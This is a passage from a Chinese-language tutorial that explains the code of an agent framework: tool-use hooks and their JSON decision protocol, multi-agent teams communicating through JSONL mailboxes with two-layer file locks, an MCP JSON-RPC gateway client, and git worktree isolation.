# 1. 把 hook 事件信息序列化成 JSON
input_json = _build_input_json(event, hook_input)
# → {"hook_event_name":"PreToolUse","tool_name":"Write","tool_input":{...},...}

# 2. 启动子进程，把 JSON 写进 stdin
proc = await asyncio.create_subprocess_shell(
    cmd.command, stdin=PIPE, stdout=PIPE, stderr=PIPE
)
stdout_bytes, _ = await proc.communicate(input=input_json.encode("utf-8"))

# 3. 解析子进程 stdout 为 JSON
stdout_str = stdout_bytes.decode("utf-8").strip()
output = _parse_output(stdout_str)
```

> 子进程通过 **stdin** 收到完整的 hook 上下文（事件名、工具名、参数、工作目录…），通过 **stdout** 返回决策。这是 hook 和 Agent 之间的唯一通信协议。

**子进程返回的 JSON 格式**（[hooks/engine.py:389-444](hooks/engine.py#L389-L444) `_parse_output()`）：

```json
// 标准格式：让 Agent 做决策
{
  "hookSpecificOutput": {
    "decision": {
      "behavior": "allow",
      "message": "文件路径在白名单中",
      "updatedInput": {},
      "updatedPermissions": [{"tool": "Write:src/main.py", "rule": "allow"}]
    }
  },
  "systemMessage": "已自动放行 src/main.py 的写入操作",
  "continue": true
}

// 简化格式：只给行为
{"behavior": "deny"}

// 不表态：返回空字符串 → Agent 走默认流程
""
```

> **三种行为：** `"allow"` 放行、`"deny"` 拒绝、`"block"` 阻止并中断 LLM 当前轮。空字符串 = hook 不表态，Agent 继续走权限检查或默认流程。

---

#### 第 6 步：loop.py 中三个 hook 触发点——工具执行生命周期

[agent/loop.py:699-775](agent/loop.py#L699-L775) — `_execute_tool()` 中的 hook 集成：

```python
async def _execute_tool(self, tool_use, context):
    tool_name = tool_use.name
    input_data = tool_use.input

    # ━━━ 触发点 1: PreToolUse（执行前）━━━
    pre_result = await self._run_pre_tool_use_hook(tool_name, input_data, tool_use.id)
    if pre_result and pre_result.behavior == "deny":
        return (tool, ToolResult(is_error=True, content="Hook blocked"))  # 阻止

    # ━━━ 权限检查 ━━
    permission_result = await self._check_permission(tool_name, input_data)
    # ... deny → 返回错误

    # ━━━ 真正执行 ━━
    result = await tool.call(input_data, context)

    # ━━━ 触发点 2: PostToolUse（成功后）━━━
    await self._run_post_tool_use_hook(tool_name, input_data, tool_use.id, result)

    return (tool, result)

    # ━━━ 触发点 3: PostToolUseFailure（异常/权限拒绝时）━━━
    except Exception as e:
        error_result = ToolResult(is_error=True, ...)
        await self._run_post_tool_use_failure_hook(tool_name, input_data, tool_use.id, error_result)
```

> **三个触发点的区别：**
> - **PreToolUse** → hook 可以在工具执行前**阻止**（`behavior: "deny"` → 工具不执行）
> - **PostToolUse** → 工具已执行成功，hook 只能**观察**（输出不阻塞流程）
> - **PostToolUseFailure** → 工具执行失败，hook 记录/告警

[agent/loop.py:947-973](agent/loop.py#L947-L973) — `_run_pre_tool_use_hook()` 实现：

```python
async def _run_pre_tool_use_hook(self, tool_name, input_data, tool_use_id):
    matchers = self.hook_configs.get(HookEvent.PRE_TOOL_USE, [])
    if not matchers:
        return None    # ← 没有配置 PreToolUse hook，直接跳过，零开销

    hook_input = HookInput(
        hook_event_name="PreToolUse",
        tool_name=tool_name,
        tool_input=input_data,
        tool_use_id=tool_use_id,
        cwd=self.config.working_dir,
    )

    async for result in execute_hooks(
        HookEvent.PRE_TOOL_USE, hook_input, matchers,
        match_query=tool_name,    # ← 用工具名（"Bash"、"Write"）匹配 matcher
        ...
    ):
        if result.output and result.output.decision:
            d = result.output.decision
            if d.behavior in ("deny", "block"):
                return d   # ← 第一个 deny/block 就停
    return None
```

> ① 先检查有没有配置，没有则直接 return None，零开销。有配置才进 `execute_hooks` → ② 内部按 matcher 匹配当前工具 → ③ 匹配到的 hook stdout 返回 deny/block → 框架阻止工具执行。第一个 deny/block 就停，后续 hook 不再跑。


---

#### 第 7 步：异步 hook——跑在后台不阻塞

[hooks/async_registry.py](hooks/async_registry.py)：

```python
# settings.json 中配置 async: true 的 hook：
#   engine.py 检测到 async_mode → asyncio.create_task() 丢后台 → 立即返回
#   async_registry 把进程对象存入 _pending_hooks 字典

# 每轮 Agent Loop 开始时：
#   check_for_async_hook_responses() → 遍历 _pending_hooks
#     → 检查进程 returncode（None = 还在跑）
#     → 已完成 → 读 stdout → 解析 JSON 响应 → 标记 response_attachment_sent
#     → 超时 → kill 进程 → 移除

# 会话结束时：
#   finalize_pending_async_hooks() → kill 所有还在跑的 → 清空注册表
```

> 异步 hook 的设计：**不阻塞 Agent，但结果也不会丢失**。`async: true` 的 hook 启动后立即返回（Agent 不等它），但 `async_registry` 持续监控。等 hook 跑完了，下一轮 Agent Loop 轮询时会发现结果并注入消息列表。

---

#### 第 8 步：会话级临时 hook——技能和 Agent 自带 hook

除了 `settings.json` 的持久化 hook，还有两种临时 hook，存在内存中：

**Session Hook**（[hooks/session_hooks.py](hooks/session_hooks.py)）— 会话期间的临时 hook：
```python
# SKILL.md frontmatter 里可以写 hooks:
# ---
# name: my-skill
# hooks:
#   PreToolUse:
#     - matcher: "Write"
#       hooks:
#         - type: command
#           command: "python validate.py"
# ---

# 技能加载时 → register_skill_hooks() → add_session_hook()
# 会话结束时      → clear_session_hooks()
```

**Function Hook**（[hooks/session_hooks.py:110-151](hooks/session_hooks.py#L110-L151)）— Python 回调函数 hook：
```python
# 添加一个函数回调 hook（不需要子进程）:
add_function_hook(
    session_id="abc",
    event="PreToolUse",
    matcher="Write",
    callback=lambda input: print(f"About to write: {input.tool_input['file_path']}"),
    error_message="Write validation failed",
)
```

> **三种 hook 来源的层次：**
> - `settings.json` → 持久化，跨会话生效（用户配置）
> - Session Hook → 临时，当前会话生效（技能/Agent 自带）
> - Function Hook → 临时，比如任务完成时自动清理临时文件，这是程序自己的内部逻辑，用户根本不需要知道 hook 的存在


#### 27 个 Hook 事件全景

| 分类 | 事件 | 触发时机 | mini-agent 已激活 |
|------|------|---------|:-:|
| **工具** | `PreToolUse` | 工具执行前（可阻止） | ✅ |
| | `PostToolUse` | 工具执行成功后（观察） | ✅ |
| | `PostToolUseFailure` | 工具执行失败后 | ✅ |
| **权限** | `PermissionRequest` | 权限弹窗前（可自动决策） | ✅ |
| | `PermissionDenied` | 权限被拒绝后 | ✅ |
| **会话** | `SessionStart` | 新会话开始 | ✅ |
| | `SessionEnd` | 会话结束 | ✅ |
| **对话** | `UserPromptSubmit` | 用户提交消息 | ✅ |
| | `Stop` | Agent 完成回复前 | ✅ |
| **子Agent** | `SubagentStart` | 子 Agent 启动 | ✅ |
| | `SubagentStop` | 子 Agent 停止 | ✅ |
| **上下文** | `PreCompact` | 压缩前（可阻止） | ✅ |
| **任务** | `TaskCreated` | 后台任务创建 | ✅ |
| | `TaskCompleted` | 后台任务完成 | ✅ |
| **其他** | `Notification` / `StopFailure` / `TeammateIdle` / `Elicitation` / `ElicitationResult` / `ConfigChange` / `WorktreeCreate` / `WorktreeRemove` / `InstructionsLoaded` / `CwdChanged` / `FileChanged` / `Setup` | 各自特定时机 | ❌ (类型已定义) |


---

### 11. Multi-Agent Collaboration — 团队创建 + 消息通信 + 子 Agent 生成 + Autonomous 自主任务发现 ⭐⭐⭐⭐

**第 11 步：LLM 调 TeamCreate → `team_tools.py` 写团队配置 → init_mailbox() 创建 `.claude/mailbox/` JSONL inbox → Agent tool 读 get_current_team() + harness 加载 `.claude/agents/*.md` → spawn 子 AgentLoop + register_agent() 注册到 mailbox → 子 agent 调 SendMessage 写目标 inbox JSONL → `loop.py` 每轮 drain_messages() + shutdown 协议处理 → autonomous idle 扫描 `.tasks/` claim 抢占 → 无任务超时 shutdown → TeamDelete cleanup

所属文件：`tools/team_tools.py` — `TeamCreateTool.call()` → `TeamDeleteTool.call()`
        `tools/agent_tool.py` — `AgentTool.call()` → harness 模式 + mailbox 注册
        `tools/send_message.py` — `SendMessageTool.call()` → 写 JSONL inbox
        `tools/mailbox.py` — `MailboxManager` → JSONL inbox 文件 + RequestStore + 协议消息
        `tools/send_message.py` — `SendMessageTool.call()` → `drain_messages()`

TeamCreate 写团队配置文件到 .claude/teams/{name}/config.json，记录成员列表和 lead agent ID。Agent tool spawn 子 agent 前读 `get_current_team()` 获取当前团队信息，注入到子 agent 的 system prompt 中。子 agent 通过 SendMessage 按名字（不是 UUID）发消息给队友，消息写入目标 inbox 队列。Agent Loop 每轮调 `drain_messages()` 排空 inbox 并注入 messages——LLM 下轮就能看到。TeamDelete 检查非 leader 活跃成员，全部结束后删团队目录。

---

#### 一句话定义

**多 Agent 协作是一个轻量级的消息传递系统** — TeamCreate 创建团队文件记录成员，Agent tool 以 team_name 参数 spawn 子 agent，SendMessage 按名字（不用 UUID）发消息给队友，消息通过 inbox 队列自动投递到 Agent Loop。

---

#### 三个工具的分工

| 工具 | 干什么 | 谁调用 |
|------|--------|--------|
| **TeamCreate** | 写团队配置文件到 .claude/teams/，设置当前团队 | LLM |
| **Agent** | spawn 子 agent（autonomous=true 进入自主任务发现模式） | LLM |
| **SendMessage** | 普通消息 / 广播 / shutdown 协议消息 | LLM / Agent |
| **TaskList** | 扫描 .tasks/ 目录，列出可用任务 | LLM / autonomous Agent |
| **TaskUpdate** | claim 抢占 / complete 完成 / release 释放任务 | LLM / autonomous Agent |
| **TeamDelete** | 检查活跃成员 → 清理团队目录 → 清空当前团队 | LLM |

> SendMessage 用名字而不是 UUID。Autonomous Agent 通过 TaskList + TaskUpdate 自主扫描抢占任务，无需 Leader 分配。

---

#### 第 1 步：TeamCreate — 创建团队

[tools/team_tools.py](tools/team_tools.py) — TeamCreateTool.call()：

```python
async def call(self, input_data, context):
    team_name = input_data["team_name"]
    description = input_data.get("description", "")

    # 检查是否已有 team（一个 leader 只能管一个团队）
    if _current_team:
        return ToolResult(content="Already leading team...", is_error=True)

    # 生成唯一名称（如果已存在则加随机后缀）
    final_name = team_name
    if _read_team_file(team_name):
        suffix = os.urandom(3).hex()
        final_name = f"{team_name}-{suffix}"

    # 写团队配置文件
    team_file = {
        "name": final_name,
        "description": description,
        "createdAt": int(time.time() * 1000),
        "leadAgentId": f"team-lead@{final_name}",
        "members": [
            {
                "agentId": f"team-lead@{final_name}",
                "name": "team-lead",
                "joinedAt": int(time.time() * 1000),
                "cwd": os.getcwd(),
            },
        ],
    }
    _write_team_file(final_name, team_file)
    set_current_team({"team_name": final_name, ...})

    return ToolResult(content=f"Team created: {final_name}\n"
                              f"Use Agent tool with team_name=\"{final_name}\" to spawn teammates")
```

> 团队配置文件存在 .claude/teams/{name}/config.json。不是内存中的临时结构——进程重启后团队仍然存在。

```
.claude/teams/
├── my-team/
│   └── config.json    → {"name": "my-team", "members": [...], "leadAgentId": "..."}
└── my-team-a3f2/
    └── config.json    → 重名时自动加随机后缀
```

---

#### 第 2 步：Agent tool — spawn 队友

[tools/agent_tool.py](tools/agent_tool.py) — `AgentTool.call()`，harness 优先模式：

```python
async def call(self, input_data, context):
    description = input_data["description"]
    prompt = input_data["prompt"]
    subagent_type = input_data.get("subagent_type", "")

    # 读取当前团队信息，注入到子 agent 的系统提示中
    from tools.team_tools import get_current_team
    team = get_current_team()
    team_context = ""
    if team:
        team_context = (
            f"\n\nYou are part of team \"{team.get('team_name')}\". "
            f"Use SendMessage to communicate with teammates by name."
        )

    # ━━━ Harness 模式：尝试加载 .claude/agents/{type}.md ━━━
    agent_def = _load_agent_definition(agents_dir, subagent_type)

    if agent_def:
        # .md 文件存在 → harness 控制 system_prompt（LLM 碰不了）
        system_prompt = agent_def["body"] + team_context
    else:
        # .md 文件不存在 → 回退，主 Agent 临时编写 prompt
        system_prompt = (
            f"You are a sub-agent. Task: {description}\n\n"
            "Work autonomously..." + team_context
        )

    # 注册 agent frontmatter hooks（从 .md 文件提取）
    if agent_def and agent_def["frontmatter"].get("hooks"):
        register_agent_hooks(agent_id=agent_id,
                             agent_frontmatter={"hooks": agent_def["frontmatter"]["hooks"]},
                             agent_name=subagent_type)

    # ━━━ 后台模式（默认）━━━
    if run_in_background:
        task = self._task_store.create("local_agent", description)
        self._task_runner.launch(task, user_message=prompt,
                                 config=self._config, tool_registry=self._tool_registry,
                                 system_prompt=system_prompt, agent_name=agent_id)
        return ToolResult(content=f"...launched in background.\n  Task ID: {task.id}\n...")
        # ↑ 立刻返回，不等子 Agent 跑完

    # ━━━ 同步模式（run_in_background=false）━━━
    sub_loop = AgentLoop(self._config, self._tool_registry)
    all_output = []
    async for chunk in sub_loop.run(
        user_message=prompt,      # ← 主 Agent 给的任务描述
        system_prompt=system_prompt,  # ← harness 或主 Agent 写的行为指令
    ):
        all_output.append(chunk)

    return ToolResult(content=f"Sub-agent completed: {description}\n\n{result}")
```

> **Harness 模式：** `.claude/agents/{type}.md` 存在时，system_prompt 从文件读取——主 Agent 只决定"启动哪个类型"，不能改写子 Agent 的行为指令。`.md` 文件不存在时回退到主 Agent 自行编写 prompt，保证临时一次性子 Agent 也能正常创建。
>
> 和 Skill fork 模式一样——harness 控制边界，LLM 只负责决策"要不要启动"。

---

##### 为什么默认走后台

同步模式那个 `async for` 会**等到子 Agent 把它自己的整个循环跑完**才返回。加上 AgentTool 的 `is_concurrency_safe` 是 False（不进并行批次），结果是：一次派 3 个子 Agent，它们一个接一个跑，总时间是 3 倍。

```
同步：  0s ──2s agent-1
             2s ──4s agent-2
                  4s ──6s agent-3      总计 6s

后台：  0s ─┬─2s agent-1
            ├─2s agent-2
            └─2s agent-3               总计 2s
```

第 17 章的实测：3 个子 Agent 并行墙钟 **4.6s**，串行需 **11.8s**，spawn 本身只花 110ms。

后台模式的结果靠 `TaskPoller` 每轮注入完成通知（第 9 章），模型再调 `TaskOutput` 取全文。**代价是多花 2 轮**——所以单个委托时传 `run_in_background=false` 反而更划算，工具 description 里也是这么引导模型的。

---

#### 第 3 步：Mailbox — 持久化 JSONL inbox + 协议消息

[tools/mailbox.py](tools/mailbox.py) — 基于 JSONL 文件的持久化通信通道。替代旧版内存字典 `_message_queues`。

```
.claude/mailbox/
├── main.jsonl              ← 主 Agent 的 inbox（每行一条 JSON 消息）
├── agent-066c740f.jsonl    ← 子 Agent 的 inbox（每 spawn 一个建一个）
├── agent-066c740f.jsonl.lock  ← 双层锁的锁文件（见下）
└── requests.json           ← RequestStore（协议请求 pending/approved/rejected 状态）
```

```python
class MailboxManager:
    def send(self, sender, recipient, msg_type, content, ...):
        """往 recipient 的 JSONL 文件追加一行消息"""
        msg = MailboxMessage(msg_id=..., sender=sender, msg_type=msg_type, ...)
        with open(f"{self.mailbox_dir}/{recipient}.jsonl", "a") as f:
            f.write(json.dumps(msg) + "\n")

    def drain(self, agent_name):
        """读出所有消息 → 清空文件 → 返回列表（全程持锁，见下）"""
        with exclusive_file_lock(锁文件):
            messages = [解析每一行 JSONL]
            open(path, "w").close()  # 已消费，清空
        return messages

    def broadcast(self, sender, msg_type, content):
        """向所有已知 agent 发消息（'*' 收件人）"""

    # ━ RequestStore ━
    def create_request(self, type, sender, recipient): ...
    def resolve_request(self, request_id, status): ...  # approved/rejected
```

**消息类型：`message`（普通通信）、`broadcast`（广播给所有队友）。请求文件：`shutdown_request--approved/rejected`（关闭协议）为什么要走协议而不是直接 kill？ 子 Agent 可能正在写文件，直接 kill 会留下半截状态。协议让子 Agent 自己决定"现在能不能安全关闭"；`plan_approval_request/response`（审批协议）子 Agent 不能自作主张做危险操作，得先拿到授权；`mode_set_request`（模式切换）Lead 让子 Agent 切换工作模式。.jsonl是消息，requests.json是状态。

**普通消息示例**（Alice 给 Bob 发消息）：

```
SendMessage(to="Bob", message="asyncio 3.13 有哪些新特性？")

→ Bob.jsonl 追加一行:
{"msg_id":"f298...","sender":"Alice","recipient":"Bob",
 "msg_type":"message","content":"asyncio 3.13 有哪些新特性？",...}
```

> 旧版用内存字典 `_message_queues`，进程重启消息全丢。新版 JSONL 文件持久化——消息写磁盘，崩溃恢复后 inbox 仍在。`requests.json` 追踪协议请求状态，避免一次性消息丢失导致不一致。

---

##### 为什么 drain 必须持锁

`drain` 是一个**读-改-写**序列：读出全部消息 → 清空文件。这两步之间如果有新消息到达，清空动作就会把它一起抹掉：

```
时刻 1   drainer A: 读出 [m1, m2]
时刻 2   sender  B: 追加 m3          ← 挤在中间
时刻 3   drainer A: 清空文件          ← m3 被抹掉，永远没人收到
```

所以 [tools/mailbox.py:155-168](tools/mailbox.py#L155-L168) 把「读 + 清空」整体放进一把锁，[send 的追加](tools/mailbox.py#L122)也持同一把锁。

锁本身是双层的（[utils/file_lock.py](utils/file_lock.py)）——这一点值得单独记住：

```python
with _get_process_lock(路径):        # 第 1 层：进程内 threading.RLock
    with _exclusive_windows_lock(...):  # 第 2 层：跨进程 msvcrt / fcntl
```

只有第 2 层是不够的。**Windows 的 `msvcrt.locking` 按进程判定，不按文件句柄**：同进程第二个线程锁同一区间会立刻抛 `OSError(36) Resource deadlock avoided`，而不是排队。而 mini-agent 的子 Agent 全是**同进程协程**，恰好落在这个盲区里——实测 12 线程并发发送会丢 29/180 条。

> 这也解释了为什么参考实现 OpenHarness 只用单层文件锁就够：它的队友跑在**子进程**里。同样叫"文件锁"，防跨进程竞争和防线程竞争是两件事，抄之前要先确认并发模型是否一致。详见第 16 章「兜底代码的三个陷阱」。

回归测试见 [test_resilience.py](test/test_resilience.py) 第 10 组：12 个发送线程 × 15 条 + 3 个 drain 线程并发，断言 180 条一条不少。

#### 第 4 步：Agent Loop 轮询 inbox

[agent/loop.py](agent/loop.py) — _run_loop() 每轮迭代开始时：

```python
while True:
    # ... task poller ...

    # ---- Mailbox 轮询（JSONL inbox drain） ----
    from tools.send_message import drain_messages
    from tools.mailbox import SHUTDOWN_REQUEST, SHUTDOWN_APPROVED, SHUTDOWN_REJECTED

    inbox_msgs = drain_messages(agent_name)
    if inbox_msgs:
        for msg in inbox_msgs:
            msg_type = msg.get("msg_type", "message")
            sender = msg.get("from", "unknown")

            if msg_type == SHUTDOWN_REQUEST:
                # 关闭请求 → 高优先级注入，附带 response 指令
                context.messages.append({
                    "role": "user",
                    "content": f"[SHUTDOWN REQUEST from {sender}]\n"
                               f"Request ID: {msg.get('request_id')}\n"
                               f"Respond with SendMessage(to=\"{sender}\", "
                               f"msg_type=\"shutdown_approved\" or \"shutdown_rejected\", ...)"
                })
            elif msg_type in (SHUTDOWN_APPROVED, SHUTDOWN_REJECTED):
                status = "APPROVED" if msg_type == SHUTDOWN_APPROVED else "REJECTED"
                context.messages.append({"role": "user", ...})
            else:
                # 普通消息 → 标准 inbox 格式
                context.messages.append({
                    "role": "user",
                    "content": f"[Inbox from {sender}]\n"
                               f"Summary: {msg.get('summary')}\n\n{msg.get('message')}"
                })
```

> 每轮检查 mailbox。协议消息（shutdown_request 等）以特殊格式注入，附带 response 指令引导 LLM 正确回复。普通消息以标准 inbox 格式注入。



#### 第 5 步：TeamDelete — 解散团队

[tools/team_tools.py](tools/team_tools.py) — TeamDeleteTool.call()：

```python
async def call(self, input_data, context):
    if not _current_team:
        return ToolResult(content="No active team to delete.", is_error=True)

    team_name = _current_team.get("team_name")

    # 检查是否有活跃的非 leader 成员
    team_file = _read_team_file(team_name)
    non_lead = [m for m in team_file.get("members", [])
                if m.get("name") != "team-lead" and m.get("isActive") is not False]
    if non_lead:
        return ToolResult(content=f"Cannot cleanup: {len(non_lead)} active members", is_error=True)

    # 清理团队目录 + 清空当前团队
    _cleanup_team_directories(team_name)
    set_current_team({})
    return ToolResult(content=f"Team {team_name} disbanded.")
```

---

#### 完整协作流程

场景：Lead Agent 在 worktree 隔离区投放 3 个修复任务，2 个 Worker 进入 autonomous 模式自主抢任务并行修复，通过 mailbox 通信，完成后 shutdown。

```
Step 1: 初始化
  main.py → init_mailbox(project_dir) → 创建 .claude/mailbox/
  AgentLoop.run(agent_name="main") → register_agent("main")

Step 2: Lead 进入隔离区 + 投放任务
  LLM: EnterWorktree(name="fix-sprint")
       → .claude/worktrees/fix-sprint/ 创建（含项目文件副本）
       → cwd 切到隔离区

  LLM: TaskCreate(subject="Fix API_KEY", ...)  → .tasks/a_xxx.json
       TaskCreate(subject="Add login validation", ...) → .tasks/a_yyy.json
       TaskCreate(subject="Update SMTP config", ...)  → .tasks/a_zzz.json
       # Lead 只负责投放任务，不指定谁来做

Step 3: Worker 进入 autonomous 模式自主抢任务
  LLM: Agent(subagent_type="code-reviewer",
             prompt="进入 autonomous 模式，扫描 .tasks/ 自主工作",
             autonomous=true)
       → harness 读 .claude/agents/code-reviewer.md → system_prompt
       → register_agent("worker-001")
       → 子 AgentLoop 启动（autonomous=True）

  LLM: Agent(subagent_type="code-reviewer", autonomous=true)
       → register_agent("worker-002")
       → 子 AgentLoop 启动

Step 4: Workers 自主扫描 + 抢占 + 修复
  worker-001 AgentLoop idle 轮询:
    → drain_messages("worker-001") → 空
    → TaskList(filter="available") → 3 个 pending 任务
    → TaskUpdate(task_id="a_xxx", action="claim") → 抢占成功（写入 .tasks/a_xxx.json）
    → 注入 "[AUTONOMOUS TASK] Fix API_KEY" → LLM 执行修复

  worker-002 同时:
    → TaskList → 2 个剩余 pending 任务
    → claim("a_yyy") → 抢占成功
    # 不会抢到同一个任务 — claim 先读后写，第二个 worker 读时 owner 已被设

Step 5: Worker 间 mailbox 通信
  worker-002 修完 auth.py:
    SendMessage(to="worker-001", message="auth.py 输入验证已加，config.py 改好了吗？")
    → mailbox.send() → .claude/mailbox/worker-001.jsonl

  worker-001 下轮 drain:
    → 收到 "[Inbox from worker-002] auth.py done"
    → 回复: SendMessage(to="worker-002", message="config.py 已改好")

Step 6: Autonomous idle → shutdown
  worker-001 修完 t1 又完成 t3 → 再次扫描:
    TaskList(filter="available") → 无可用任务
    → idle 3 轮 → yield "[IDLE: no tasks, shutting down]" → return

  worker-002 修完 t2 → 扫描无任务 → idle 3 轮 → shutdown

Step 7: Lead 收尾
  LLM: ExitWorktree(action="keep") → cwd 切回
  用户手动检查 worktree 中的修改 → git merge

生成的配置文件:
  .claude/worktrees/fix-sprint/           — 隔离区（含所有修改后的文件）
  .claude/mailbox/main.jsonl              — 主 Agent inbox
  .claude/mailbox/worker-*.jsonl          — Worker inbox
  .tasks/a_xxx.json / a_yyy.json / ...    — 任务文件（status=completed, owner=worker-*）
```

> **关键设计决策：Leader 不分配任务，只投放任务。** Worker 在 autonomous 模式下自主扫描 `.tasks/`、自主抢占、自主执行。Leader 不指定"谁做什么"——通过 claim 机制自然负载均衡，避免了集中式调度。Worker 间通过 mailbox 通信协调。



---

### 12. MCP Protocol — JSON-RPC 2.0 网关 + 工具代理 + 资源管理 ⭐⭐⭐⭐

**第 12 步：启动时 main.py 读 `.claude-plugin/plugin.json` → McpClientManager.load_from_plugin() → 创建 McpClient 连网关 → Agent 运行时 LLM 调 ToolSearch 发现 MCP 工具 → MCPTool 通用代理发 JSON-RPC 调用 → ListMcpResources/ReadMcpResource 资源发现**

所属文件：`services/mcp_client.py` — `McpClientManager.load_from_plugin()` → `McpClient._rpc_call()`
        `tools/tool_search.py` — `ToolSearchTool.call()` → `_search_tools_with_keywords()`
        `tools/mcp_tool.py` — `MCPTool.call()`
        `tools/mcp_resources.py` — `ListMcpResourcesTool` / `ReadMcpResourceTool`

MCP (Model Context Protocol) 是 Agent 与外部工具服务器的标准协议。你的 Agent 通过 HTTP JSON-RPC 2.0 连到本地网关（`127.0.0.1:8765`），网关内部管着所有 MCP Server 子进程。Agent 不直接管子进程——只负责 POST JSON，网关负责转发和进程管理。

---

#### 完整调用链（先看全局再拆解）

```
启动时:
  main.py → McpClientManager.load_from_plugin()
    → 读 .claude-plugin/plugin.json
    → 创建 McpClient("gateway", "http://127.0.0.1:8765")

运行时:
  LLM: "有没有能查 GitHub 的工具？"
    → ToolSearch(query="github")
    → 返回: mcp__gateway__fetch, ...

  LLM: MCP(mcp_server="gateway", mcp_tool="fetch", url="https://example.com")
    → MCPTool → McpClientManager.get_client("gateway")
    → POST http://127.0.0.1:8765
        {"jsonrpc":"2.0","method":"fetch","params":{"url":"..."},"id":1}
    → 网关返回: {"jsonrpc":"2.0","result":"页面内容是...","id":1}
    → LLM 拿到网页内容
```

---

#### 第 1 步：启动加载 — plugin.json → McpClientManager → McpClient

你只需要写这个文件（`.claude-plugin/plugin.json`）：

```json
{
  "mcpServers": {
    "gateway": {
      "url": "http://127.0.0.1:8765"
    }
  }
}
```

[main.py](main.py) 启动时自动加载：

```python
mcp_manager = McpClientManager()
mcp_manager.load_from_plugin(config.working_dir)   # ← 读 plugin.json，注册网关
```

[services/mcp_client.py](services/mcp_client.py) — `load_from_plugin()` 内部做的事：

```python
def load_from_plugin(self, project_dir):
    config = json.load(open(".claude-plugin/plugin.json"))
    for name, cfg in config["mcpServers"].items():
        self.add_server(name, cfg["url"], cfg.get("headers"))
        # → 创建 McpClient("gateway", "http://127.0.0.1:8765")
```

`add_server` 和 `get_client` 是底层 API，你不需要手动调。

---

#### 第 2 步：McpClient — JSON-RPC 2.0 通信

[services/mcp_client.py](services/mcp_client.py) — 每个 McpClient 对应一个网关：

```python
class McpClient:
    def __init__(self, url: str, headers: dict = None):
        self.url = url           # 网关地址
        self.headers = headers or {}

    def _post(self, method: str, params: dict = None) -> dict:
        """发送 JSON-RPC 2.0 请求"""
        payload = {"jsonrpc": "2.0", "method": method, "params": params or {}, "id": 1}
        req = Request(self.url, data=json.dumps(payload).encode(),
                      headers={"Content-Type": "application/json"}, method="POST")
        with urlopen(req) as resp:
            return json.loads(resp.read().decode())

    def list_tools(self):    return self._post("tools/list")       # 问网关有什么工具
    def call_tool(self, ...): return self._post(tool_name, args)   # 让网关干活
    def list_resources(self): return self._post("resources/list")  # 问网关有什么资源
```

**三个操作的具体例子（以你的 fetch 网关为例）：**

```
list_tools():
  → POST http://127.0.0.1:8765
  Body: {"jsonrpc":"2.0","method":"tools/list","params":{},"id":1}
  ← {"jsonrpc":"2.0","result":{"tools":[{"name":"fetch","description":"抓取网页"}]},"id":1}

call_tool("fetch", {"url":"https://example.com"}):
  → POST http://127.0.0.1:8765
  Body: {"jsonrpc":"2.0","method":"fetch","params":{"url":"..."},"id":1}
  ← {"jsonrpc":"2.0","result":"页面内容是...","id":1}

list_resources():
  → POST http://127.0.0.1:8765
  Body: {"jsonrpc":"2.0","method":"resources/list","params":{},"id":1}
  ← {"jsonrpc":"2.0","result":{"resources":[...]},"id":1}
```

> 三个操作本质上一样——POST 一段 JSON，网关返回一段 JSON。区别只在 `method` 字段。

---

#### 第 3 步：ToolSearch — MCP 工具发现

[tools/tool_search.py](tools/tool_search.py) — MCP 工具是延迟加载的，LLM 用 ToolSearch 按需发现：

```python
class ToolSearchTool(Tool):
    async def call(self, input_data, context):
        query = input_data["query"]
        # select:<name> → 直接选择
        # 关键词搜索 → CamelCase 拆分 + MCP 前缀解析 + 多维度评分
        matches = _search_tools_with_keywords(query, deferred_tools, ...)
        return ToolResult(content=f"Found {len(matches)} match(es):\n" + ...)
```

**为什么延迟加载？** MCP 服务器可能有很多工具（几十上百个），全部注册到 ToolRegistry 会撑爆 system prompt。LLM 只在需要时调 ToolSearch，按关键词搜，按需加载——token 只在用到时才消耗。

---

#### 第 4 步：MCPTool — 通用工具代理

[tools/mcp_tool.py](tools/mcp_tool.py) — 一个工具代理所有 MCP 服务器工具：

```python
class MCPTool(Tool):
    name = "mcp"
    description = "Call a tool on a connected MCP server."

    async def call(self, input_data: dict, context) -> ToolResult:
        server_name = input_data.pop("mcp_server", None)   # "gateway"
        tool_name = input_data.pop("mcp_tool", None)       # "fetch"
        # input_data 剩下的字段（如 url="https://example.com"）→ 传给 MCP 工具

        if not server_name or not tool_name:
            return ToolResult(content="MCPTool requires mcp_server and mcp_tool.",
                              is_error=True)

        # 1. 找到对应的网关客户端
        client = self._mcp_manager.get_client(server_name)
        if client is None:
            return ToolResult(content=f"MCP server '{server_name}' not found.",
                              is_error=True)

        # 2. 确保已连接（没连就先连）
        if not client.connected:
            await client.connect()

        # 3. 调网关干活 → 前面讲的 JSON-RPC POST
        result = await client.call_tool(tool_name, input_data)
        return ToolResult(content=result)
```

LLM 调 `MCP(mcp_server="gateway", mcp_tool="fetch", url="https://example.com")`，MCPTool 从 `input_data` 中取出 `mcp_server` 和 `mcp_tool` → 找到对应的 `McpClient` → `call_tool("fetch", {"url":...})` → POST JSON-RPC 到网关 → 返回结果。

> MCPTool 不需要为每个 MCP 工具写一个 Python 类——它是通用代理。`mcp_server` + `mcp_tool` 决定路由到哪个网关、调哪个工具。网关有几个工具、新增了什么工具，MCPTool 都不用改代码。



---

### 13. Worktree Isolation — Git 工作区隔离 + 并行实验 ⭐⭐⭐

**第 13 步：LLM 调 EnterWorktree → `worktree_tools.py` → `utils/worktree.py` create_worktree_for_session() → git worktree add → cwd 切换 → 所有工具在隔离区工作 → LLM 调 ExitWorktree → keep_worktree() 保留或 cleanup_worktree() 删除**

所属文件：`utils/worktree.py` — `create_worktree_for_session()` → `cleanup_worktree()` → `keep_worktree()` → `validate_worktree_slug()`
        `tools/worktree_tools.py` — `EnterWorktreeTool.call()` → `ExitWorktreeTool.call()`

`create_worktree_for_session()` 执行 `git worktree add -b worktree/{slug} .claude/worktrees/{slug} <当前分支>`，创建独立的 working directory。EnterWorktree 用 `os.chdir()` 把进程工作目录切到 worktree 路径——所有后续文件操作（Read/Write/Edit/Bash）自然限定在 worktree 内。ExitWorktree(action="keep") 保留分支和目录，ExitWorktree(action="remove") 调 `cleanup_worktree()` 执行 `git worktree remove`，有未提交变更时需要 `discard_changes: true` 确认。

> **注意它不适合做多 Agent 并行隔离。** `_current_worktree_session` 是模块级单例，一次只能有一个活跃 worktree，语义是"当前会话切过去"而不是"每个子 Agent 一份"。子 Agent 是同进程协程、共享同一个 cwd，真要并行改文件得另想办法（参考实现 OpenHarness 在 autopilot 里是每张任务卡一个 worktree + 独立子进程）。

---

#### 一句话定义

